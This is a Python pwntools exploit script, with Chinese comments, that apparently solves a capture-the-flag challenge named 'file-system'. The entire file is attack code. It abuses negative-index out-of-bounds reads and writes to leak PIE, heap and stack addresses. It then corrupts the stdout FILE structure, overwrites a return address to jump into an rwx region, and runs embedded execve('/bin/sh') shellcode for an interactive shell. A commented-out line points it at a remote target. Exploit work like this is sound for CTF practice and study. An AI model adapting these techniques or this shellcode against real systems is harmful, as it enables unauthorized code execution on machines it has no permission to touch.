#!/usr/bin/env python3
# file-system：负数下标越界 -> 改 stdout 缓冲 -> 跳 rwx 区执行 shellcode
from pwn import *
context.log_level = "debug"
context.arch = "amd64"

# helper（原作者的 pwn_std）
def uu64(b): return u64(b.ljust(8, b"\x00"))

p = process("./bin/chall")
# p = remote("TARGET", PORT)

# 1) 先打开大量文件，让 file_list 上堆满真实指针
for i in range(0x18):
    p.sendlineafter(b"> ", b"1")        # open
    p.sendlineafter(b"filename: ", b"flag")

# 2) show(-11) 泄 pie / heap / stack
p.sendlineafter(b"> ", b"3")            # show
p.sendlineafter(b"index: ", b"-11")
pie   = uu64(p.recvn(6)) - (0x643782441008 - 0x64378243c000)
hb    = uu64(p.recvn(6)) - 0x84c0
stack = uu64(p.recvn(6)) - 0xaf

# 3) 改 _IO_2_1_stdout_ 的 _IO_buf_base/_IO_buf_end
p.sendlineafter(b"> ", b"2")            # edit
p.sendlineafter(b"index: ", b"-8")
p.sendafter(b"content: ", p64(hb) + p64(pie + 0x5010) + p64(pie + 0x5018))

# 4) 改 edit 返回地址 -> rwx 区
shellcode_addr = 0x20250000
shellcode = b'H\xbb/bin/sh\x00ST_1\xf6j;X\x99\x0f\x05\x00\x00\x00'
p.sendlineafter(b"> ", b"2")
p.sendlineafter(b"index: ", b"-11")
p.sendafter(b"content: ", p64(stack - 0x30 - 0x28))

# 5) 写入 shellcode 并跳到它
p.sendlineafter(b"> ", b"2")
p.sendlineafter(b"index: ", b"-5")
p.sendafter(b"content: ", shellcode + p64(shellcode_addr) + p64(0) + p64(shellcode_addr))

p.interactive()
